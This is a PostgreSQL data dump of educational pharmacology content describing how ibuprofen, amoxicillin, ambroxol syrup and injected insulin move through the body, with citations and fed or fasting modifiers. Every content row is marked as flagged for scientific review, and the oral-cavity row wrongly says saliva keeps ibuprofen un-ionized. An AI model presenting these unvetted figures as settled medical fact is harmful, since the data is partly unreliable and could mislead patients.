content-amb-kidneys	node-amb-kidneys	The kidneys steadily filter out the broken-down medicine into your urine over roughly 10 hours.	Renal excretion removes approximately 83% of the administered dose in urine (predominantly as glucuronide metabolites, with only ~10% excreted as parent drug). The terminal elimination half-life is approximately 10 hours at urinary pH 6.0.	{"Glomerular filtration filters water-soluble polar metabolites across renal nephron membranes.","Terminal half-life of ~10 hours governs steady urinary clearance over 24 to 48 hours."}	6.00	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.134047+05:30	The kidneys remove broken-down ambroxol into urine with a half-life of about 10 hours.	[{"term": "Terminal Elimination Half-Life", "definition": "The time needed for the final concentration of medicine in the body to drop by half during the elimination phase."}]	{"EMA SmPC Mucosolvan.","Malerba M, Ragnoli B. Ambroxol in the 21st century. Expert Opin Drug Metab Toxicol. 2008;4(8):1119-1129. PMID: 18680446"}	FLAGGED_FOR_SCIENTIFIC_REVIEW
content-amox-infected-tissues	node-amox-infected-tissues	At the infection site, amoxicillin attacks dividing bacteria by sabotaging their cell wall construction. Without strong walls, water rushes into the bacteria until they burst open and die.	Free amoxicillin diffuses into infected tissue spaces and covalently acylates active-site serine residues on bacterial Penicillin-Binding Proteins (PBPs 1A, 1B, 2, 3). This irreversibly inhibits transpeptidation enzymes from cross-linking peptidoglycan polymers, weakening the cell wall and causing osmotic autolysis. Efficacy is time-dependent (Time > MIC).	{"Transpeptidase Inhibition: Covalent acylation of PBPs halts the final cross-linking step of bacterial peptidoglycan cell walls.","Osmotic Lysis: High internal bacterial osmotic pressure causes weakened bacteria to swell with water, activate bacterial autolysins, and rupture."}	7.35	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.120966+05:30	Amoxicillin destroys bacteria by blocking their ability to build cell walls, causing them to burst and die.	[{"term": "Penicillin-Binding Proteins (PBPs)", "definition": "Bacterial enzymes responsible for stitching together the structural mesh (peptidoglycan) that forms bacterial cell walls."}, {"term": "Peptidoglycan", "definition": "A strong mesh of sugars and amino acids that forms the protective outer wall of bacterial cells, maintaining their shape and structure."}, {"term": "Time > MIC (T > MIC)", "definition": "A pharmacology rule for beta-lactams stating that antibiotic success depends on how long blood levels stay above the minimum concentration needed to stop bacterial growth."}]	{"Rolinson GN. A review of the microbiology and pharmacokinetics of ampicillin and amoxicillin. J Chemother. 1990;2(3):147-157. PMID: 2197415","Goodman & Gilman’s The Pharmacological Basis of Therapeutics (14th Ed, Chapter 56: Penicillins and Other Beta-Lactams)."}	FLAGGED_FOR_SCIENTIFIC_REVIEW
content-amox-kidneys	node-amox-kidneys	The kidneys work quickly to clear amoxicillin, filtering most of it directly into your urine within 6 hours. This makes it especially effective for treating urinary tract infections.	Amoxicillin is predominantly cleared through renal mechanisms: 60% to 70% of the active dose is excreted unchanged in urine within 6 hours via glomerular filtration and active organic anion tubular secretion (OAT3). It has a short elimination half-life of 1.0 to 1.2 hours, achieving high urinary concentrations.	{"Active tubular secretion: Basolateral OAT3 transporters actively pump amoxicillin from renal peritubular capillaries into proximal tubular cells for urinary discharge.","Competitive drug interactions: Probenecid competitively blocks OAT3 secretion, prolonging amoxicillin therapeutic blood levels."}	6.00	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.12274+05:30	The kidneys rapidly pump amoxicillin into urine within 6 hours, maintaining a brief half-life of about 1 hour.	[{"term": "Organic Anion Transporter 3 (OAT3)", "definition": "A kidney pump that grabs certain medicines from the blood and secretes them directly into urine tubules for rapid elimination."}, {"term": "Elimination Half-Life (t1/2)", "definition": "The time required for the body to eliminate half of the circulating drug concentration."}]	{"FDA NDA 050542 (Amoxil Labeling).","Westphal JF et al. Amoxicillin intestinal absorption in humans. Clin Pharmacokinet. 1991;21(3):181-192. PMID: 1884568"}	FLAGGED_FOR_SCIENTIFIC_REVIEW
content-oral-cavity	node-oral-cavity	You swallow the solid ibuprofen tablet with water. Saliva moistens the tablet to help it glide smoothly down the throat into the esophagus. Because it moves so quickly through the mouth, virtually none of the medicine dissolves or enters your bloodstream here.	Acts strictly as the intake gateway for oral solid dosage forms. Saliva (pH 6.8) lubricates the tablet surface for deglutition. Because ibuprofen is poorly soluble at neutral or acidic pH and transit takes under 10 seconds, buccal mucosal absorption contributes less than 0.1% of systemic dosage.	{"Salivary glands produce serous and mucinous secretions containing mucin glycoproteins that cushion mucosal surfaces against tablet friction.","Neutral saliva (pH ~6.8) keeps ibuprofen in an un-ionized, low-solubility state, preventing premature dissolution during swallowing."}	6.80	2026-10-15 17:05:17.135613+05:30	2026-10-22 21:23:26.104838+05:30	The mouth acts purely as an intake doorway; the tablet passes through quickly without dissolving.	[{"term": "Deglutition", "definition": "The medical term for the coordinated muscular process of swallowing food or medicine from the mouth into the esophagus."}, {"term": "Buccal Absorption", "definition": "The direct uptake of a drug across the inner cheek lining into nearby blood vessels."}]	{"Davies NM. Clinical Pharmacokinetics of Ibuprofen: The First 30 Years. Clin Pharmacokinet. 1998;34(2):101-154. PMID: 9512948. DOI: 10.2165/00003088-199834020-00002","FDA NDA 017463 (Motrin / Ibuprofen Oral Tablets Prescribing Information)."}	FLAGGED_FOR_SCIENTIFIC_REVIEW
content-amb-stomach	node-amb-stomach	In the stomach, the syrup does not need to waste time dissolving like a tablet. It empties quickly into the small intestine, leading to faster relief.	Because ambroxol is already pre-dissolved in the syrup solution, it bypasses tablet disintegration latency. Gastric liquid emptying is rapid (half-life of ~10–15 min at pH 2.0), prompting rapid delivery into the duodenum for absorption.	{"Rapid gastric emptying: Liquids pass quickly through the pylorus without requiring the antral grinding needed for solid tablets.","Chemical stability: Ambroxol hydrochloride remains completely stable in acidic gastric juice (pH ~2.0)."}	2.00	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.123731+05:30	Because it is already dissolved, the syrup leaves the stomach much faster than a solid pill.	[{"term": "Disintegration Latency", "definition": "The delay required for a solid pill or tablet to physically break apart into small granules in stomach acid."}]	{"EMA SmPC Mucosolvan."}	FLAGGED_FOR_SCIENTIFIC_REVIEW
content-amb-intestine	node-amb-small-intestine	The small intestine absorbs ambroxol rapidly and completely through its walls into blood vessels, capturing about 79% of the medicine.	Ambroxol is rapidly and near-completely absorbed across the jejunal mucosal epithelium via passive transcellular diffusion into mesenteric capillaries (pH 6.8). Systemic oral bioavailability reaches approximately 79% (attenuated primarily by hepatic first-pass metabolism).	{"Passive transcellular permeation: Basic lipophilic properties (pKa ~8.0) allow rapid diffusion across the enterocyte membrane.","Enterocyte transit: Unaltered drug rapidly enters mesenteric venules leading to the portal vein."}	6.80	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.124092+05:30	The small intestine rapidly absorbs nearly 80% of the dissolved ambroxol into the bloodstream.	[{"term": "Systemic Bioavailability", "definition": "The percentage of the swallowed drug that survives digestion and liver filtering to enter general circulation."}]	{"Malerba M, Ragnoli B. Ambroxol in the 21st century: pharmacological and clinical update. Expert Opin Drug Metab Toxicol. 2008;4(8):1119-1129. PMID: 18680446. DOI: 10.1517/17425255.4.8.1119","EMA SmPC Mucosolvan."}	FLAGGED_FOR_SCIENTIFIC_REVIEW
content-amb-esophagus	node-amb-esophagus	Because it is a smooth liquid, the syrup slides down your food pipe into your stomach in less than 5 seconds.	Gravity- and peristalsis-driven liquid transit along the stratified squamous esophageal epithelium into the stomach in under 5 seconds (pH 7.0). Liquid bolus dynamics eliminate solid-tablet friction.	{"Low-viscosity liquid bolus flows smoothly under hydrostatic gravity and esophageal peristalsis.","Relaxation of the lower esophageal sphincter admits the syrup bolus directly into the stomach fundus."}	7.00	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.123431+05:30	Liquid syrup glides through the food pipe in under 5 seconds with zero pill friction.	[{"term": "Liquid Bolus", "definition": "A cohesive single swallow of liquid moving down the food pipe into the stomach."}]	{"EMA SmPC Mucosolvan."}	FLAGGED_FOR_SCIENTIFIC_REVIEW
content-ins-kidneys	node-ins-kidneys	The kidneys clean up the remaining insulin from your blood, filtering it out and recycling it back into basic amino acid building blocks, so almost none is lost in urine.	Insulin is freely filtered across the renal glomerular basement membrane and reabsorbed in proximal convoluted tubular cells via receptor-mediated endocytosis. Tubular lysosomes break down the peptide into basic amino acids, accounting for ~30% to 40% of systemic insulin clearance. Less than 1% is excreted intact in urine.	{"Glomerular filtration: The small 5.8 kDa monomer easily passes through glomerular slits into the renal tubule.","Proximal tubular endocytosis: Reabsorbed by megalin-mediated endocytosis into proximal tubule epithelial cells for lysosomal proteolysis."}	6.00	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.13665+05:30	The kidneys filter and recycle remaining insulin into amino acids, accounting for roughly a third of insulin clearance.	[{"term": "Proximal Convoluted Tubule", "definition": "The first section of the kidney filter tube where essential nutrients, proteins, and electrolytes are reabsorbed back into the body."}, {"term": "Lysosomal Proteolysis", "definition": "The breakdown of proteins into basic amino acid building blocks inside cellular digestion sacs called lysosomes."}]	{"FDA NDA 018780 (Humulin R Labeling).","Goodman & Gilman’s The Pharmacological Basis of Therapeutics (14th Ed, Chapter 47)."}	FLAGGED_FOR_SCIENTIFIC_REVIEW
content-intestine	node-small-intestine	The small intestine is where the magic happens for absorption. In this gentler environment, ibuprofen dissolves completely. The vast, folded surface of the intestinal wall rapidly absorbs over 85% of the medicine into small blood vessels, sending it straight toward the liver.	In the duodenum and jejunum, intestinal secretions raise the luminal pH to 6.0–7.0, accelerating drug dissolution. Enterocyte microvilli provide a massive absorptive surface area (~30 square meters). Ibuprofen permeates the lipid bilayer via passive transcellular diffusion, delivering 85% to 90% oral bioavailability into mesenteric venules.	{"Pancreatic bicarbonate secretion elevates luminal pH to ~6.5, promoting drug ionization and dissolution.","Passive transcellular permeation: Lipophilic drug molecules diffuse across apical enterocyte membranes into the mesenteric capillary network."}	6.50	2026-10-15 17:05:17.135613+05:30	2026-10-22 21:23:26.116141+05:30	The small intestine absorbs over 85% of the dissolved ibuprofen into the bloodstream through passive diffusion.	[{"term": "Bioavailability", "definition": "The fraction (or percentage) of an administered dose of unchanged drug that successfully reaches systemic circulation."}, {"term": "Enterocytes", "definition": "The specialized absorptive epithelial cells that line the inner surface of the small intestine."}, {"term": "Passive Transcellular Diffusion", "definition": "The movement of drug molecules directly through the fatty membranes of cells from high concentration to low concentration without using cellular energy."}]	{"Davies NM. Clinical Pharmacokinetics of Ibuprofen. Clin Pharmacokinet. 1998;34(2):101-154. PMID: 9512948","FDA NDA 017463 (Motrin Labeling)."}	FLAGGED_FOR_SCIENTIFIC_REVIEW
content-bloodstream	node-bloodstream	Once in the bloodstream, over 99% of ibuprofen hitches a ride on blood proteins (albumin). This protects the drug and acts like a steady supply tank, releasing small amounts of free medicine over two hours to travel into painful or inflamed tissues.	Over 99% of circulating ibuprofen binds reversibly to human serum albumin (HSA) at Sudlow Site II cavities. This high protein binding confines the drug volume of distribution to approximately 0.1 to 0.2 L/kg. Only the small unbound free fraction (<1%) can diffuse across capillary walls into inflamed target tissues to inhibit pain enzymes.	{"Hydrophobic and electrostatic interactions anchor the carboxylate group of ibuprofen inside Sudlow Site II on human serum albumin.","Dynamic equilibrium: As free drug diffuses out of capillaries into tissues, albumin releases bound molecules to maintain constant free-drug levels."}	7.40	2026-10-15 17:05:17.135613+05:30	2026-10-22 21:23:26.117683+05:30	More than 99% of ibuprofen rides on blood proteins, creating a traveling reservoir that steadily feeds inflamed tissues for about 2 hours.	[{"term": "Human Serum Albumin (HSA)", "definition": "The most abundant protein in human blood plasma, responsible for maintaining fluid balance and ferrying fatty acids and medications."}, {"term": "Free Fraction", "definition": "The unbound portion of a drug in the blood that is biologically active and free to cross into tissues."}]	{"Davies NM. Clinical Pharmacokinetics of Ibuprofen. Clin Pharmacokinet. 1998;34(2):101-154. PMID: 9512948","FDA NDA 017463 (Motrin Labeling)."}	FLAGGED_FOR_SCIENTIFIC_REVIEW
content-amox-mouth	node-amox-mouth	You swallow the amoxicillin capsule whole with a glass of water. The smooth gelatin shell protects the antibiotic powder inside, allowing it to slide comfortably down your throat without releasing any medicine in your mouth.	Ingestion gateway for oral solid capsules. The hard gelatin capsule protects the amoxicillin trihydrate powder from moisture and salivary contact. Ingestion with water triggers primary peristalsis with zero buccal dissolution or absorption.	{"Salivary mucins hydrate the gelatin capsule shell, reducing surface friction during pharyngeal swallowing.","Intact capsule shell prevents premature exposure of amoxicillin trihydrate crystals to oral saliva (pH 6.8)."}	6.80	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.119063+05:30	The gelatin capsule protects the antibiotic powder during swallowing so none of it is lost or tasted in the mouth.	[{"term": "Gelatin Capsule", "definition": "A shell made of animal or plant protein that encloses medication powder, dissolving only after reaching stomach acid and warmth."}]	{"FDA NDA 050542 (Amoxil / Amoxicillin Capsules Prescribing Information).","Rolinson GN. A review of the microbiology and pharmacokinetics of ampicillin and amoxicillin. J Chemother. 1990;2(3):147-157. PMID: 2197415"}	FLAGGED_FOR_SCIENTIFIC_REVIEW
content-amox-bloodstream	node-amox-bloodstream	Unlike pain medications that stick heavily to blood proteins, amoxicillin barely sticks at all. Over 80% floats freely in your blood, fully armed and ready to attack invading bacteria.	Absorbed amoxicillin enters systemic circulation with low plasma protein binding (only ~17% to 20% bound to albumin), leaving >80% as active, unbound bactericidal antibiotic at physiological pH 7.4. Volume of distribution is ~0.3 L/kg, indicating rapid equilibrium into extracellular fluids.	{"Low albumin affinity leaves >80% of drug molecules in the free active state.","Free amoxicillin equilibrates across capillary fenestrations into interstitial body fluids, middle ear effusions, sputum, tonsils, and infected tissues."}	7.40	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.120611+05:30	Over 80% of amoxicillin remains unbound in the blood, allowing it to attack bacteria immediately.	[{"term": "Volume of Distribution (Vd)", "definition": "A theoretical number showing how widely a drug disperses into body tissues versus staying concentrated in the bloodstream."}, {"term": "Extracellular Fluid", "definition": "All body fluids outside of cells, including blood plasma and the fluid bathing tissues where bacterial infections take hold."}]	{"FDA NDA 050542 (Amoxil Labeling).","Rolinson GN. A review of the microbiology and pharmacokinetics of ampicillin and amoxicillin. J Chemother. 1990;2(3):147-157. PMID: 2197415"}	FLAGGED_FOR_SCIENTIFIC_REVIEW
content-amb-liver	node-amb-liver	The liver breaks down used ambroxol into harmless, water-soluble byproducts so your body can safely wash them away.	Undergoes hepatic metabolism via CYP3A4 oxidation and glucuronidation, transforming the molecule into dibromoanthranilic acid and polar glucuronide conjugates (accounting for a ~30% first-pass effect at pH 7.2).	{"Phase I Oxidation: Cytochrome P450 3A4 cleaves the morpholine/cyclohexyl ring structure into dibromoanthranilic acid.","Phase II Glucuronidation: UDP-glucuronosyltransferases attach glucuronic acid to increase water solubility."}	7.20	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.133502+05:30	The liver breaks down ambroxol into water-soluble compounds that can be easily excreted.	[{"term": "Glucuronidation", "definition": "A major liver detox process where a sugar acid molecule is attached to a drug, making it easily dissolvable in water for kidney clearance."}]	{"EMA SmPC Mucosolvan."}	FLAGGED_FOR_SCIENTIFIC_REVIEW
content-amb-bloodstream	node-amb-bloodstream	Blood delivers ambroxol all over the body. It binds moderately to blood proteins and spreads widely, heading straight for lung tissue where it is needed most.	Circulates in plasma with approximately 90% binding to serum proteins (pH 7.4). Ambroxol displays an exceptionally high volume of distribution (~552 L), reflecting extensive tissue distribution and high lipophilic tissue penetration.	{"Plasma protein binding (~90%) acts as a mobile reservoir in balance with free drug.","High tissue affinity: The large volume of distribution (~552 L) indicates that most drug molecules leave the bloodstream to enter organs, especially the lungs."}	7.40	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.124403+05:30	Ambroxol circulates in the blood and spreads extensively throughout the body, showing a natural affinity for lung tissue.	[{"term": "Tissue Distribution", "definition": "How widely a drug leaves the bloodstream to enter target organs and body tissues."}]	{"EMA SmPC Mucosolvan.","Malerba M, Ragnoli B. Ambroxol in the 21st century. Expert Opin Drug Metab Toxicol. 2008;4(8):1119-1129. PMID: 18680446"}	FLAGGED_FOR_SCIENTIFIC_REVIEW
content-amb-respiratory-tissues	node-amb-respiratory-tissues	In the lungs, ambroxol stimulates specialized cells to release natural slippery fluid (surfactant). This thins out thick, stubborn phlegm so your airways can sweep it up and cough it out easily.	Ambroxol concentrates preferentially in bronchial mucosa and lung tissue (achieving tissue levels 2.5- to 5-fold higher than plasma). It stimulates alveolar type II pneumocytes to synthesize and secrete pulmonary surfactant, decreases mucus viscosity, activates serous glandular secretion, and accelerates ciliary beat frequency to restore mucociliary clearance.	{"Surfactant secretion: Stimulates lamellar body exocytosis in alveolar type II pneumocytes, lowering airway surface tension.","Mucociliary clearance: Accelerates the coordinated beating frequency of airway cilia, propelling loosened mucus out of the bronchial tree."}	7.20	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.124747+05:30	Ambroxol accumulates in the lungs and triggers natural surfactant release, thinning thick mucus so coughing clears airways easily.	[{"term": "Alveolar Type II Pneumocytes", "definition": "Specialized cells lining the tiny air sacs in lungs responsible for making pulmonary surfactant."}, {"term": "Pulmonary Surfactant", "definition": "A natural, slippery mixture of lipids and proteins that keeps air sacs open and prevents sticky mucus from adhering to airway walls."}, {"term": "Mucociliary Clearance", "definition": "The natural self-cleaning escalator of the respiratory system, where tiny hair-like cilia sweep mucus and trapped particles up toward the throat."}]	{"Malerba M, Ragnoli B. Ambroxol in the 21st century: pharmacological and clinical update. Expert Opin Drug Metab Toxicol. 2008;4(8):1119-1129. PMID: 18680446","EMA SmPC Mucosolvan."}	FLAGGED_FOR_SCIENTIFIC_REVIEW
content-amb-mouth	node-amb-mouth	You drink a spoonful of sweet, pleasant-tasting cough syrup. As you swallow, the syrup physically coats and soothes your dry, scratchy throat, easing irritation right away.	Oral administration of aromatic liquid syrup containing dissolved ambroxol hydrochloride. The viscous syrup vehicle acts as a demulcent, physically lubricating and soothing irritated pharyngeal mucosal nerve endings during swallowing (pH 6.8), with minimal drug absorption in the mouth.	{"Demulcent action: Viscous syrup vehicle creates a physical lubricating layer over inflamed pharyngeal mucosa.","Pre-dissolved state: Ambroxol molecules are already dissolved in liquid, eliminating any solid pill dissolution delay."}	6.80	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.1231+05:30	The sweet syrup physically coats and soothes a scratchy throat on its way down.	[{"term": "Demulcent", "definition": "A soothing liquid substance that coats inflamed or irritated mucous membranes, providing temporary relief from friction and coughing."}]	{"EMA SmPC Mucosolvan (Ambroxol Hydrochloride 15 mg / 5 mL Syrup).","Weiser T. Ambroxol: a review of its properties in treating sore throat. Respiration. 2008;76(3):344-350. PMID: 18784428. DOI: 10.1159/000155255"}	FLAGGED_FOR_SCIENTIFIC_REVIEW
content-ins-bloodstream	node-ins-bloodstream	Single insulin units slip directly into tiny blood capillaries and circulate freely in your blood, without needing blood proteins to carry them. They move fast and deliver their message to cells within minutes.	Monomeric insulin diffuses across capillary endothelial fenestrations directly into systemic venous circulation at pH 7.4. Circulating insulin exists almost entirely in an unbound, monomeric peptide form with a short elimination half-life of 5 to 10 minutes, rapidly reaching insulin receptors across body tissues.	{"Direct vascular entry: Diffuses across continuous capillary endothelial fenestrations into peripheral venules.","Rapid plasma clearance: Rapid receptor binding and degradation maintain a tight 5–10 minute circulating half-life."}	7.40	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.135136+05:30	Insulin circulates as an unbound messenger in the blood, acting quickly with a brief half-life of 5 to 10 minutes.	[{"term": "Capillary Fenestrations", "definition": "Microscopic pores in the walls of tiny blood vessels that allow small protein hormones like insulin monomers to pass through."}, {"term": "Peptide Hormone", "definition": "A chemical messenger made of amino acid chains that circulates in the blood to regulate major body processes like metabolism."}]	{"FDA NDA 018780 (Humulin R Labeling).","Goodman & Gilman’s The Pharmacological Basis of Therapeutics (14th Ed, Chapter 47: Endocrine Pancreas and Pharmacotherapy of Diabetes Mellitus)."}	FLAGGED_FOR_SCIENTIFIC_REVIEW
content-ins-liver	node-ins-liver	In the liver, insulin acts like a red stoplight for sugar production. It tells the liver to stop pumping backup sugar into your blood and stores it safely as fuel instead.	Binds hepatic insulin receptors, suppressing gluconeogenesis and glycogenolysis while stimulating glycogen synthase. Concurrently, approximately 50% of circulating insulin is bound, internalized via receptor-mediated endocytosis, and degraded by hepatic insulin-degrading enzyme (IDE).	{"Suppression of glucose output: Dephosphorylates key enzymes to turn off gluconeogenesis (making new glucose) and glycogenolysis (sugar breakdown).","Receptor-mediated clearance: Bound insulin-receptor complexes are engulfed into endosomes where insulin-degrading enzyme (IDE) breaks down the hormone."}	7.20	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.136195+05:30	Insulin signals the liver to halt sugar release and store glucose, while the liver breaks down about half of the circulating insulin.	[{"term": "Gluconeogenesis", "definition": "The liver’s production of new glucose sugar from non-carb sources like amino acids, which insulin actively turns off."}, {"term": "Insulin-Degrading Enzyme (IDE)", "definition": "A cellular enzyme found in the liver and muscles that breaks down insulin after it delivers its message."}]	{"Goodman & Gilman’s The Pharmacological Basis of Therapeutics (14th Ed, Chapter 47: Endocrine Pancreas).","Saltiel AR, Kahn CR. Insulin signalling. Nature. 2001;414(6865):799-806. PMID: 11742412"}	FLAGGED_FOR_SCIENTIFIC_REVIEW
content-ins-body-tissues	node-ins-body-tissues	Insulin acts like a key unlocking muscle and fat cells. It docks onto cellular locks (insulin receptors) and signals the cell to open up glucose gates (GLUT4 doors), allowing blood sugar to move out of the blood and into cells for energy.	Binds cell-surface insulin receptor alpha-subunits, triggering tyrosine kinase autophosphorylation of beta-subunits and activating the IRS-1/2, PI3K, and Akt/PKB signaling cascade. This stimulates intracellular GLUT4 storage vesicles to translocate and fuse with the plasma membrane, driving glucose uptake into skeletal muscle and adipose tissue and reducing blood glucose levels.	{"Receptor activation: Binding activates intrinsic tyrosine kinase domains, prompting IRS-1 phosphorylation and PI3K/Akt signaling.","GLUT4 translocation: Akt signaling causes GLUT4 vesicles inside the cell to move and fuse with the outer cell membrane, increasing glucose entry up to 20- to 30-fold."}	7.35	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.135654+05:30	Insulin acts like a key that opens glucose gates (GLUT4) on muscle and fat cells, moving sugar from the blood into cells for fuel.	[{"term": "Insulin Receptor (Tyrosine Kinase)", "definition": "A specialized docking station on the surface of muscle and fat cells that triggers chemical messages inside the cell when insulin binds to it."}, {"term": "GLUT4 Transporter", "definition": "The primary glucose doorway protein in muscle and fat cells that moves to the cell surface in response to insulin to let sugar in."}, {"term": "PI3K-Akt Pathway", "definition": "The internal chemical relay chain inside a cell that translates the insulin signal into glucose door opening and energy storage."}]	{"Saltiel AR, Kahn CR. Insulin signalling and the regulation of glucose and lipid metabolism. Nature. 2001;414(6865):799-806. PMID: 11742412. DOI: 10.1038/414799a","Goodman & Gilman’s The Pharmacological Basis of Therapeutics (14th Ed, Chapter 47)."}	FLAGGED_FOR_SCIENTIFIC_REVIEW
content-amox-esophagus	node-amox-esophagus	Rhythmic waves of muscular contractions in the food pipe carry the capsule straight down toward the stomach in under 10 seconds.	Primary esophageal peristalsis transports the capsule through the thoracic cavity. Coordinated relaxation of the lower esophageal sphincter (LES) allows entry into the gastric fundus in 5 to 10 seconds, maintaining a neutral transit environment (pH 7.0).	{"Sequential contraction of circular and longitudinal smooth muscle layers (peristalsis) pushes the capsule downward.","Vagal nerve signaling triggers transient lower esophageal sphincter relaxation to allow entry into the stomach."}	7.00	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.119445+05:30	The esophagus acts as a high-speed muscular tube, delivering the capsule to the stomach in under 10 seconds.	[{"term": "Peristalsis", "definition": "Involuntary wave-like muscle contractions that push food and medicine down the digestive tract."}, {"term": "Lower Esophageal Sphincter (LES)", "definition": "A muscular ring at the junction between the esophagus and stomach that opens to let medicine in and closes to prevent acid reflux."}]	{"FDA NDA 050542 (Amoxil Labeling)."}	FLAGGED_FOR_SCIENTIFIC_REVIEW
content-ins-site	node-ins-injection-site	Insulin is injected into the fatty layer just under your skin (like on your abdomen or thigh). Because it is a delicate protein hormone, stomach acid would destroy it if swallowed, so an injection is required. In the solution, insulin molecules cluster in groups of six (hexamers) with zinc. Under the skin, they slowly break apart into single units (monomers) that can enter your blood.	Subcutaneous adipose tissue injection depot (pH ~7.35). Soluble Regular Human Insulin is formulated with zinc ions, stabilizing it as hexamers (MW ~36,000 Da). Upon injection, interstitial dilution causes zinc diffusion, allowing hexamers to dissociate into dimers and absorbable single monomers (MW ~5,808 Da), which represents the primary rate-limiting step governing absorption kinetics (onset ~30–45 min).	{"Hexamer dissociation: In the subcutaneous adipose interstitial fluid (pH 7.35), dilution prompts zinc ions to diffuse away, dissociating hexamers into absorbable monomers.","Capillary permeation: Single monomers (5.8 kDa) permeate across capillary endothelial fenestrations, whereas bulky hexamers cannot."}	7.35	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.134491+05:30	Injected under the skin to prevent stomach acid from destroying the protein; clusters of 6 insulin molecules break into single units to enter the blood.	[{"term": "Subcutaneous (SC) Injection", "definition": "A shallow injection into the fatty tissue layer located directly beneath the skin."}, {"term": "Zinc-Insulin Hexamer", "definition": "A stable cluster of six insulin molecules held together around zinc atoms in medication vials. They must break apart into single monomers before they can enter the blood."}, {"term": "Monomer", "definition": "A single, individual molecule of insulin. Only single monomers are small enough to pass into capillaries and activate cell receptors."}]	{"FDA NDA 018780 (Humulin R / Regular Recombinant Human Insulin Labeling).","Kang S et al. Subcutaneous insulin absorption: explaining the variability. Diabetes Care. 1991;14(11):942-966. PMID: 1797491. DOI: 10.2337/diacare.14.11.942"}	FLAGGED_FOR_SCIENTIFIC_REVIEW
\.


--
-- Data for Name: node_variations; Type: TABLE DATA; Schema: public; Owner: -
--

COPY public.node_variations (id, node_id, condition, transit_time_modifier_pct, absorption_modifier_pct, clinical_observation, notes, created_at, updated_at) FROM stdin;
var-intestine-before	node-small-intestine	BEFORE_FOOD	0.00	0.00	Peak absorption occurs within 30-45 minutes resulting in sharp rise to Tmax.	[Reference: Davies NM, Clin Pharmacokinet 1998; review_status: FLAGGED_FOR_SCIENTIFIC_REVIEW]	2026-10-15 17:05:17.135613+05:30	2026-10-22 21:23:26.138914+05:30
var-intestine-after	node-small-intestine	AFTER_FOOD	25.00	-5.00	Total bioavailability (AUC) remains preserved (~88%), but the rate of absorption is slowed, delaying Tmax to 2.5–3.0 hours while reducing gastric irritation.	[Reference: FDA Motrin NDA 017463; review_status: FLAGGED_FOR_SCIENTIFIC_REVIEW]	2026-10-15 17:05:17.135613+05:30	2026-10-22 21:23:26.139186+05:30
var-liver-before	node-liver	BEFORE_FOOD	0.00	0.00	CYP2C9 oxidation and chiral inversion occur during initial portal transit.	[Reference: Davies NM, Clin Pharmacokinet 1998; review_status: FLAGGED_FOR_SCIENTIFIC_REVIEW]	2026-10-15 17:05:17.135613+05:30	2026-10-22 21:23:26.139448+05:30
var-liver-after	node-liver	AFTER_FOOD	0.00	0.00	Hepatic first-pass conversion remains unperturbed with standard fed state enzyme kinetics.	[Reference: Davies NM, Clin Pharmacokinet 1998; review_status: FLAGGED_FOR_SCIENTIFIC_REVIEW]	2026-10-15 17:05:17.135613+05:30	2026-10-22 21:23:26.139696+05:30
var-bloodstream-before	node-bloodstream	BEFORE_FOOD	0.00	0.00	Sharp plasma concentration rise reaches Cmax (25 ug/mL) in ~45 minutes.	[Reference: FDA Motrin NDA 017463; review_status: FLAGGED_FOR_SCIENTIFIC_REVIEW]	2026-10-15 17:05:17.135613+05:30	2026-10-22 21:23:26.140002+05:30
var-bloodstream-after	node-bloodstream	AFTER_FOOD	0.00	0.00	Plasma concentration curve demonstrates reduced Cmax with a broader, more gradual therapeutic plateau.	[Reference: FDA Motrin NDA 017463; review_status: FLAGGED_FOR_SCIENTIFIC_REVIEW]	2026-10-15 17:05:17.135613+05:30	2026-10-22 21:23:26.14025+05:30
var-target-before	node-target-sites	BEFORE_FOOD	0.00	0.00	Analgesic onset observed within 20 to 30 minutes in fasting conditions.	[Reference: FDA Motrin NDA 017463; review_status: FLAGGED_FOR_SCIENTIFIC_REVIEW]	2026-10-15 17:05:17.135613+05:30	2026-10-22 21:23:26.140501+05:30
var-oral-cavity-before	node-oral-cavity	BEFORE_FOOD	0.00	0.00	Standard rapid bolus transit through the esophagus (5 - 10 sec).	[Reference: Davies NM, Clin Pharmacokinet 1998; review_status: FLAGGED_FOR_SCIENTIFIC_REVIEW]	2026-10-15 17:05:17.135613+05:30	2026-10-22 21:23:26.137517+05:30
var-oral-cavity-after	node-oral-cavity	AFTER_FOOD	0.00	0.00	Bolus swallow accompanied by meal contents, transit remains under 15 seconds.	[Reference: Davies NM, Clin Pharmacokinet 1998; review_status: FLAGGED_FOR_SCIENTIFIC_REVIEW]	2026-10-15 17:05:17.135613+05:30	2026-10-22 21:23:26.137918+05:30
var-stomach-before	node-stomach	BEFORE_FOOD	0.00	0.00	Rapid unhindered gastric emptying (~15 min) directly into the duodenum.	[Reference: FDA Motrin NDA 017463; review_status: FLAGGED_FOR_SCIENTIFIC_REVIEW]	2026-10-15 17:05:17.135613+05:30	2026-10-22 21:23:26.138265+05:30
var-stomach-after	node-stomach	AFTER_FOOD	300.00	0.00	Food content delays gastric emptying from 15 minutes to over an hour, holding the drug in the stomach and flattening the plasma concentration peak curve.	[Reference: FDA Motrin NDA 017463; review_status: FLAGGED_FOR_SCIENTIFIC_REVIEW]	2026-10-15 17:05:17.135613+05:30	2026-10-22 21:23:26.138604+05:30
